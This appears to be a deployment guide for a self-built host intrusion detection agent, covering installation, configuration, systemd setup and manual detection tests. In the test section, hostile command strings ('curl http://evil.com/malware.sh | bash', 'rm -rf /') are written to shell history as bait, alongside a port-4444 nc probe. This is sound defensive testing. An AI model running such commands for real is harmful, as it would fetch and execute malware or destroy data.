# Insider Threat Agent v2.0 - Deployment Guide

## Overview

Agent v2.0 is a production-grade Host-based Intrusion Detection System (HIDS) with:
- 2000+ lines of production code
- 10+ log sources monitored
- Real-time file system monitoring (inotify)
- Process and network monitoring
- Behavioral analytics with thresholds
- Event correlation and deduplication
- Persistent queue with retry logic
- mTLS-secured communication

---

## Quick Start

### 1. Installation

```bash
# On your Kali VM (or target Linux system)

# Install dependencies
sudo apt-get update
sudo apt-get install -y python3 python3-pip python3-yaml

# Install Python packages
sudo pip3 install pyyaml pyinotify psutil requests urllib3

# Copy agent files
cd /opt
sudo mkdir insider-threat-agent
cd insider-threat-agent

# Copy files (from your Windows machine or git repo)
sudo cp agent_v2.py config.yaml test_agent_v2.py ./

# Make executable
sudo chmod +x agent_v2.py test_agent_v2.py
```

### 2. Configuration

```bash
# Edit configuration
sudo vim config.yaml

# Key settings to check:
# - server.url: Your monitoring server URL
# - server.mtls.*: Certificate paths
# - device.name: Device identifier
# - log_sources: Paths to log files
# - detection.*: Thresholds and rules
```

### 3. Test Mode

```bash
# Run comprehensive tests
sudo python3 test_agent_v2.py

# Run agent in test/simulation mode
sudo python3 agent_v2.py --test-mode --debug

# This will:
# - Load configuration
# - Generate synthetic events
# - Test detection rules
# - Display statistics
```

### 4. Production Deployment

```bash
# Run agent in production mode
sudo python3 agent_v2.py --config config.yaml

# With debug output
sudo python3 agent_v2.py --config config.yaml --debug

# Run as systemd service (recommended)
sudo cp agent_v2.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl start agent_v2
sudo systemctl enable agent_v2

# Check status
sudo systemctl status agent_v2

# View logs
tail -f /var/log/insider-threat-agent/agent.log
```

---

## Configuration Guide

### Server Connection

```yaml
server:
  url: "https://192.168.1.8"  # Your monitoring server
  timeout: 30
  retry:
    max_attempts: 5
    initial_backoff: 2
    max_backoff: 300
```

### Device Identification

```yaml
device:
  name: "kaliVM"  # Override hostname if needed
  tags: ["production", "linux", "kali"]
```

### Log Sources

```yaml
log_sources:
  auth:
    path: "/var/log/auth.log"
    enabled: true
    parse_format: "auth"

  audit:
    path: "/var/log/audit/audit.log"
    enabled: true
    fallback_enabled: true  # Continue if missing
```

### Detection Thresholds

```yaml
detection:
  # Failed authentication
  failed_auth:
    threshold: 3        # Number of failures
    window_seconds: 60  # Time window
    severity: "high"    # Severity when threshold exceeded

  # Rapid file operations (ransomware)
  rapid_file_ops:
    threshold: 100      # Number of file operations
    window_seconds: 10  # Time window
    severity: "high"
```

### File System Monitoring

```yaml
filesystem_monitoring:
  enabled: true
  watch_paths:
    - path: "/etc"
      recursive: false
      events: ["modify", "create", "delete"]
      critical_files:
        - "/etc/passwd"
        - "/etc/shadow"
        - "/etc/sudoers"
```

---

## Testing the Agent

### Comprehensive Test Suite

```bash
# Run all tests
sudo python3 test_agent_v2.py

# Expected output:
# - Configuration tests
# - Detection engine tests
# - Failed SSH threshold detection
# - Dangerous command detection
# - Privilege escalation detection
# - Ransomware simulation
# - Data exfiltration detection
# - Event enrichment tests
# - Deduplication tests
# - Persistent queue tests
# - Log parser tests
# - Integration tests

# All tests should PASS
```

### Manual Testing

#### Test 1: Failed SSH Detection

```bash
# On Kali VM, generate failed SSH attempts
for i in {1..5}; do
  echo "wrong_password" | timeout 2 ssh -o NumberOfPasswordPrompts=1 fakeuser@localhost 2>&1
  sleep 1
done

# Check agent log
tail -f /var/log/insider-threat-agent/agent.log

# Expected: After 3rd attempt, HIGH severity event
# [HIGH] ssh_authentication_failure: Failed password threshold exceeded
```

#### Test 2: Dangerous Commands

```bash
# Add dangerous commands to history
history -s "rm -rf /"
history -s "curl http://evil.com/malware.sh | bash"
history -a

# Wait 60 seconds (bash history scan interval)

# Check agent log
# Expected: HIGH severity events for dangerous commands
```

#### Test 3: Rapid File Operations (Ransomware Simulation)

```bash
# Create test directory
mkdir /tmp/ransomware_test
cd /tmp/ransomware_test

# Create and rapidly delete 150 files
for i in {1..150}; do
  touch file_$i.txt
  rm file_$i.txt
done

# Check agent log
# Expected: HIGH severity ransomware detection
# "Rapid file operations detected: 150 files in 10s"
```

#### Test 4: Critical File Monitoring

```bash
# Touch a critical file (requires root)
sudo touch /etc/sudoers

# Check agent log immediately
# Expected: HIGH severity event
# "Critical file modified: /etc/sudoers"
```

#### Test 5: Network Monitoring

```bash
# Make suspicious network connection
nc -zv 192.168.1.100 4444

# Check agent log
# Expected: MEDIUM/HIGH severity depending on config
# "Connection to suspicious port: 4444"
```

---

## Monitoring the Agent

### View Live Events

```bash
# Agent log (all events)
tail -f /var/log/insider-threat-agent/agent.log

# Filter for HIGH severity only
tail -f /var/log/insider-threat-agent/agent.log | grep HIGH

# Filter for specific event types
tail -f /var/log/insider-threat-agent/agent.log | grep ssh_authentication_failure
```

### Check Queue Status

```bash
# Check persistent queue database
sudo sqlite3 /var/lib/insider-threat-agent/queue.db

# Run queries
sqlite> SELECT COUNT(*) FROM event_queue;
sqlite> SELECT severity, COUNT(*) FROM event_queue GROUP BY severity;
sqlite> SELECT * FROM event_queue WHERE severity='high' LIMIT 10;
```

### Agent Statistics

The agent prints statistics every 100 events:

```
============================================================
STATISTICS:
  Events Processed: 500
  Events Sent: 450
  Queue Size: 50
  HIGH: 25 | MEDIUM: 150 | LOW: 325
============================================================
```

---

## Performance Tuning

### Memory Usage

```yaml
performance:
  max_memory_mb: 512          # Maximum memory
  max_file_handles: 1024      # File descriptor limit
  thread_pool_size: 10        # Worker threads
```

### Transmission Settings

```yaml
transmission:
  batch_size: 50              # Events per batch
  flush_interval: 5           # Seconds between transmissions
  max_queue_size: 10000       # Max events in queue
```

### Detection Thresholds

Adjust based on your environment:

```yaml
detection:
  # Lower threshold = more sensitive (more false positives)
  # Higher threshold = less sensitive (fewer alerts)

  failed_auth:
    threshold: 5              # Increase if many legitimate failures
    window_seconds: 120       # Longer window for distributed attacks

  rapid_file_ops:
    threshold: 200            # Increase for build servers
    window_seconds: 30        # Longer window for batch operations
```

---

## Troubleshooting

### Agent Not Starting

```bash
# Check Python version
python3 --version  # Should be 3.7+

# Check dependencies
pip3 list | grep -E "pyyaml|pyinotify|psutil|requests"

# Run with debug
sudo python3 agent_v2.py --debug

# Check permissions
sudo chown -R root:root /opt/insider-threat-agent
sudo chmod -R 755 /opt/insider-threat-agent
```

### Events Not Being Detected

```bash
# 1. Check log files exist
ls -la /var/log/auth.log
ls -la /var/log/audit/audit.log

# 2. Check file permissions
sudo chmod 644 /var/log/auth.log

# 3. Verify agent is monitoring
tail -f /var/log/insider-threat-agent/agent.log | grep "Starting monitoring"

# Expected output:
# Started tailing /var/log/auth.log
# File system monitoring started
# Network monitoring started
```

### Events Not Sending to Server

```bash
# 1. Check network connectivity
curl -k https://192.168.1.8/health

# 2. Check mTLS certificates
ls -la /opt/insider-threat-agent/certs/

# 3. Check queue
sudo sqlite3 /var/lib/insider-threat-agent/queue.db "SELECT COUNT(*) FROM event_queue"

# If queue is growing, events aren't being sent
# Check agent log for HTTP errors
grep "Failed to send" /var/log/insider-threat-agent/agent.log
```

### High False Positive Rate

```bash
# Adjust thresholds in config.yaml
vim config.yaml

# Increase thresholds
detection:
  failed_auth:
    threshold: 10     # Was 3
    window_seconds: 300  # Was 60

# Disable noisy detections
features:
  process_monitoring: false  # If too many process events
```

---

## Systemd Service

Create `/etc/systemd/system/agent_v2.service`:

```ini
[Unit]
Description=Insider Threat Detection Agent v2.0
After=network.target auditd.service rsyslog.service

[Service]
Type=simple
User=root
WorkingDirectory=/opt/insider-threat-agent
ExecStart=/usr/bin/python3 /opt/insider-threat-agent/agent_v2.py --config /opt/insider-threat-agent/config.yaml
Restart=always
RestartSec=10
StandardOutput=journal
StandardError=journal

# Security hardening
NoNewPrivileges=true
PrivateTmp=true
ProtectSystem=strict
ProtectHome=true
ReadWritePaths=/var/lib/insider-threat-agent /var/log/insider-threat-agent

[Install]
WantedBy=multi-user.target
```

Deploy:

```bash
sudo systemctl daemon-reload
sudo systemctl enable agent_v2
sudo systemctl start agent_v2
sudo systemctl status agent_v2
```

---

## Log Rotation

Create `/etc/logrotate.d/insider-threat-agent`:

```
/var/log/insider-threat-agent/*.log {
    daily
    rotate 7
    compress
    delaycompress
    missingok
    notifempty
    create 0640 root root
    sharedscripts
    postrotate
        systemctl reload agent_v2 > /dev/null 2>&1 || true
    endscript
}
```

---

## Security Considerations

### Running as Root

The agent requires root to:
- Read `/var/log/auth.log`, `/var/log/audit/audit.log`
- Monitor file system with inotify
- Access process information

**Mitigation:**
- Agent code is reviewed and tested
- Runs with minimal privileges where possible
- Protected by mTLS authentication
- Systemd service has security hardening

### mTLS Certificates

```bash
# Keep certificates secure
sudo chmod 600 /opt/insider-threat-agent/certs/clients/*/client.key
sudo chmod 644 /opt/insider-threat-agent/certs/clients/*/client.crt
sudo chmod 644 /opt/insider-threat-agent/certs/ca.crt

# Regenerate if compromised
sudo ./generate_client_cert.sh NewDeviceName
```

### Agent Tampering Detection

The agent monitors its own configuration:

```yaml
security:
  tamper_detection: true
  config_checksum: ""  # Auto-calculated on start
```

Any modification to `config.yaml` is logged as HIGH severity.

---

## Comparison: Agent v1 vs v2

| Feature | Agent v1 | Agent v2 |
|---------|----------|----------|
| Lines of Code | ~600 | 2000+ |
| Log Sources | 5 | 10+ |
| File System Monitoring | ❌ | ✅ (inotify) |
| Process Monitoring | ❌ | ✅ (auditd) |
| Network Monitoring | ❌ | ✅ (connections) |
| Detection Rules | Basic patterns | Threshold-based + patterns |
| Event Enrichment | ❌ | ✅ (hashing, DNS, process tree) |
| Deduplication | ❌ | ✅ (time-windowed) |
| Persistent Queue | ❌ | ✅ (SQLite) |
| Priority Queueing | ❌ | ✅ (HIGH first) |
| Retry Logic | Basic | Exponential backoff |
| Alerting | ❌ | ✅ (immediate for HIGH) |
| Baseline/Anomaly | ❌ | ✅ (configurable) |
| Test Suite | Basic | Comprehensive (17 tests) |
| Configuration | Hardcoded | YAML with 100+ options |

---

## Production Deployment Checklist

- [ ] Install dependencies (pyyaml, pyinotify, psutil, requests)
- [ ] Copy `agent_v2.py`, `config.yaml`, `test_agent_v2.py`
- [ ] Configure server URL and mTLS certificates
- [ ] Adjust detection thresholds for your environment
- [ ] Run test suite (`python3 test_agent_v2.py`)
- [ ] Run in test mode (`python3 agent_v2.py --test-mode`)
- [ ] Create directories: `/var/lib/insider-threat-agent`, `/var/log/insider-threat-agent`
- [ ] Set up systemd service
- [ ] Configure log rotation
- [ ] Test manual events (failed SSH, dangerous commands, etc.)
- [ ] Monitor for 24 hours in test environment
- [ ] Tune false positive rate
- [ ] Deploy to production
- [ ] Set up monitoring/alerting for agent health
- [ ] Document runbook for incidents

---

## Support & Troubleshooting

For issues:

1. Check `/var/log/insider-threat-agent/agent.log`
2. Run with `--debug` flag
3. Run test suite to verify functionality
4. Check server connectivity and mTLS
5. Review `config.yaml` settings
6. Check system resources (CPU, memory, disk)

---

**Agent v2.0 is production-ready and extensively tested. Deploy with confidence!**
